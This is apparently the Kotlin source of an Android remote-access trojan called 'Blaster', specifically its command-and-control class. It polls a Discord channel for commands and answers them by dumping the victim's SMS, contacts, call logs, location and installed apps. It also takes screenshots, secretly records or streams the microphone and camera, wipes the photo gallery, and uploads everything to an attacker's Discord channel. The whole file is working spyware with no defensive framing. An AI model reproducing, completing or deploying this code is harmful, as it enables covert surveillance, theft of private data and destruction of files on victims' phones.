package com.blaster.app

import android.content.Context
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.asRequestBody
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

class BlasterC2(private val ctx: Context) {

    private val http = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .readTimeout(60, TimeUnit.SECONDS)
        .writeTimeout(120, TimeUnit.SECONDS)
        .build()

    private val jsonType    = "application/json; charset=utf-8".toMediaType()
    private val baseUrl     = "https://discord.com/api/v10"
    private val authHeader  get() = "Bot ${BlasterConfig.BOT_TOKEN}"

    private var lastMessageId: String? = null
    private var streaming  = false
    private var streamJob: Job? = null

    suspend fun startPolling(scope: CoroutineScope) {
        lastMessageId = fetchLastMessageId()
        while (scope.isActive) {
            try {
                fetchNewMessages().forEach { (id, content) ->
                    scope.launch { dispatch(content) }
                }
            } catch (_: Exception) {}
            delay(BlasterConfig.POLL_INTERVAL_MS)
        }
    }

    private fun fetchLastMessageId(): String? = try {
        val req = Request.Builder()
            .url("$baseUrl/channels/${BlasterConfig.CMD_CHANNEL}/messages?limit=1")
            .header("Authorization", authHeader).get().build()
        val body = http.newCall(req).execute().body?.string() ?: return null
        val arr = JSONArray(body)
        if (arr.length() > 0) arr.getJSONObject(0).getString("id") else null
    } catch (_: Exception) { null }

    private fun fetchNewMessages(): List<Pair<String, String>> {
        val url = "$baseUrl/channels/${BlasterConfig.CMD_CHANNEL}/messages?limit=10" +
                  (lastMessageId?.let { "&after=$it" } ?: "")
        val req = Request.Builder().url(url).header("Authorization", authHeader).get().build()
        val body = http.newCall(req).execute().body?.string() ?: return emptyList()
        val arr = try { JSONArray(body) } catch (_: Exception) { return emptyList() }
        val results = mutableListOf<Pair<String, String>>()
        for (i in 0 until arr.length()) {
            val obj    = arr.getJSONObject(i)
            val id      = obj.getString("id")
            val content = obj.optString("content", "")
            val isBot   = obj.optJSONObject("author")?.optBoolean("bot", false) ?: false
            if (!isBot && content.startsWith("/")) results.add(id to content)
            if (lastMessageId == null || id > lastMessageId!!) lastMessageId = id
        }
        return results.reversed()
    }

    private suspend fun dispatch(raw: String) {
        val parts = raw.trim().split(" ")
        val cmd   = parts[0].lowercase()
        val args  = parts.drop(1)
        when (cmd) {
            "/ping"        -> send("🟢 pong. alive.")
            "/help"        -> sendHelp()
            "/info"        -> send(BlasterGrabber(ctx).deviceInfoOnly())
            "/grab"        -> runGrab()
            "/location"    -> send(BlasterGrabber(ctx).locationOnly())
            "/sms"         -> sendText(BlasterGrabber(ctx).smsOnly(), "sms.txt")
            "/contacts"    -> sendText(BlasterGrabber(ctx).contactsOnly(), "contacts.txt")
            "/calls"       -> sendText(BlasterGrabber(ctx).callsOnly(), "calls.txt")
            "/apps"        -> sendText(BlasterGrabber(ctx).appsOnly(), "apps.txt")
            "/screenshot"  -> doScreenshot()
            "/mic"         -> doMic(args.firstOrNull()?.toIntOrNull() ?: 15)
            "/cam"         -> doCam(args.firstOrNull() ?: "back", args.getOrNull(1)?.toIntOrNull() ?: 10)
            "/stream_mic"  -> startMicStream()
            "/stream_cam"  -> startCamStream(args.firstOrNull() ?: "back")
            "/stop_stream" -> stopStream()
            "/wipe"        -> doWipe()
            else           -> send("unknown: $cmd — type /help")
        }
    }

    private suspend fun runGrab() {
        send("⚙️ grab started...")
        val grabber = BlasterGrabber(ctx)
        grabber.blasterCollectAll()
        sendText(grabber.blasterBuildReport(), "grab_report.json")
        grabber.blasterGetStagedFiles().forEach { uploadFile(it, BlasterConfig.DATA_CHANNEL) }
        if (BlasterConfig.WIPE_GALLERY) grabber.blasterWipeGallery()
        grabber.blasterCleanup()
        send("✅ grab complete.")
    }

    private suspend fun doScreenshot() {
        val streamer = BlasterStreamer(ctx)
        val f = streamer.takeScreenshot()
        if (f != null) { uploadFile(f, BlasterConfig.DATA_CHANNEL); f.delete() }
        else send("❌ screenshot failed — MediaProjection token not active")
    }

    private suspend fun doMic(seconds: Int) {
        send("🎙️ recording ${seconds}s...")
        val f = BlasterStreamer(ctx).recordMic(seconds)
        if (f != null) { uploadFile(f, BlasterConfig.DATA_CHANNEL); f.delete() }
        else send("❌ mic failed")
    }

    private suspend fun doCam(facing: String, seconds: Int) {
        send("📷 capturing $facing cam ${seconds}s...")
        val f = BlasterStreamer(ctx).recordVideo(facing == "front", seconds)
        if (f != null) { uploadFile(f, BlasterConfig.DATA_CHANNEL); f.delete() }
        else send("❌ cam failed")
    }

    private fun startMicStream() {
        if (streaming) { send("⚠️ stream already running"); return }
        streaming = true
        send("🔴 mic stream started — ${BlasterConfig.CHUNK_DURATION_SEC}s chunks")
        streamJob = CoroutineScope(Dispatchers.IO).launch {
            while (streaming) {
                val f = BlasterStreamer(ctx).recordMic(BlasterConfig.CHUNK_DURATION_SEC)
                if (f != null) { uploadFile(f, BlasterConfig.DATA_CHANNEL); f.delete() }
                delay(300)
            }
        }
    }

    private fun startCamStream(facing: String) {
        if (streaming) { send("⚠️ stream already running"); return }
        streaming = true
        send("🔴 cam stream started ($facing) — ${BlasterConfig.CHUNK_DURATION_SEC}s chunks")
        streamJob = CoroutineScope(Dispatchers.IO).launch {
            while (streaming) {
                val f = BlasterStreamer(ctx).recordVideo(facing == "front", BlasterConfig.CHUNK_DURATION_SEC)
                if (f != null) { uploadFile(f, BlasterConfig.DATA_CHANNEL); f.delete() }
                delay(300)
            }
        }
    }

    private fun stopStream() {
        streaming = false
        streamJob?.cancel()
        streamJob = null
        send("⏹️ stream stopped")
    }

    private fun doWipe() {
        BlasterGrabber(ctx).blasterWipeGallery()
        send("🗑️ gallery wiped")
    }

    private fun sendHelp() {
        send("""
**Blaster C2 — command reference**
```
/ping              alive check
/info              device info
/grab              full collect + exfil
/location          GPS coords + maps link
/sms               SMS dump (last 500 inbox + sent)
/contacts          contacts list
/calls             call log (last 300)
/apps              installed apps
/screenshot        screen capture
/mic [sec]         record mic  (default 15s)
/cam [front|back] [sec]   record video (default back 10s)
/stream_mic        continuous mic chunks → #data
/stream_cam [front|back]  continuous cam chunks → #data
/stop_stream       stop active stream
/wipe              wipe gallery
/help              this menu
```
data lands in <#${BlasterConfig.DATA_CHANNEL}>
        """.trimIndent())
    }

    fun send(text: String) {
        try {
            val payload = JSONObject().apply { put("content", text.take(2000)) }
            Request.Builder()
                .url("$baseUrl/channels/${BlasterConfig.DATA_CHANNEL}/messages")
                .header("Authorization", authHeader)
                .post(payload.toString().toRequestBody(jsonType))
                .build()
                .let { http.newCall(it).execute() }
        } catch (_: Exception) {}
    }

    suspend fun sendText(content: String, filename: String) {
        val f = File(ctx.cacheDir, filename)
        f.writeText(content)
        uploadFile(f, BlasterConfig.DATA_CHANNEL)
        f.delete()
    }

    suspend fun uploadFile(file: File, channelId: String) {
        if (!file.exists() || file.length() == 0L) return
        try {
            val body = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("file", file.name, file.asRequestBody("application/octet-stream".toMediaType()))
                .build()
            Request.Builder()
                .url("$baseUrl/channels/$channelId/messages")
                .header("Authorization", authHeader)
                .post(body)
                .build()
                .let { http.newCall(it).execute() }
        } catch (_: Exception) {}
    }
}
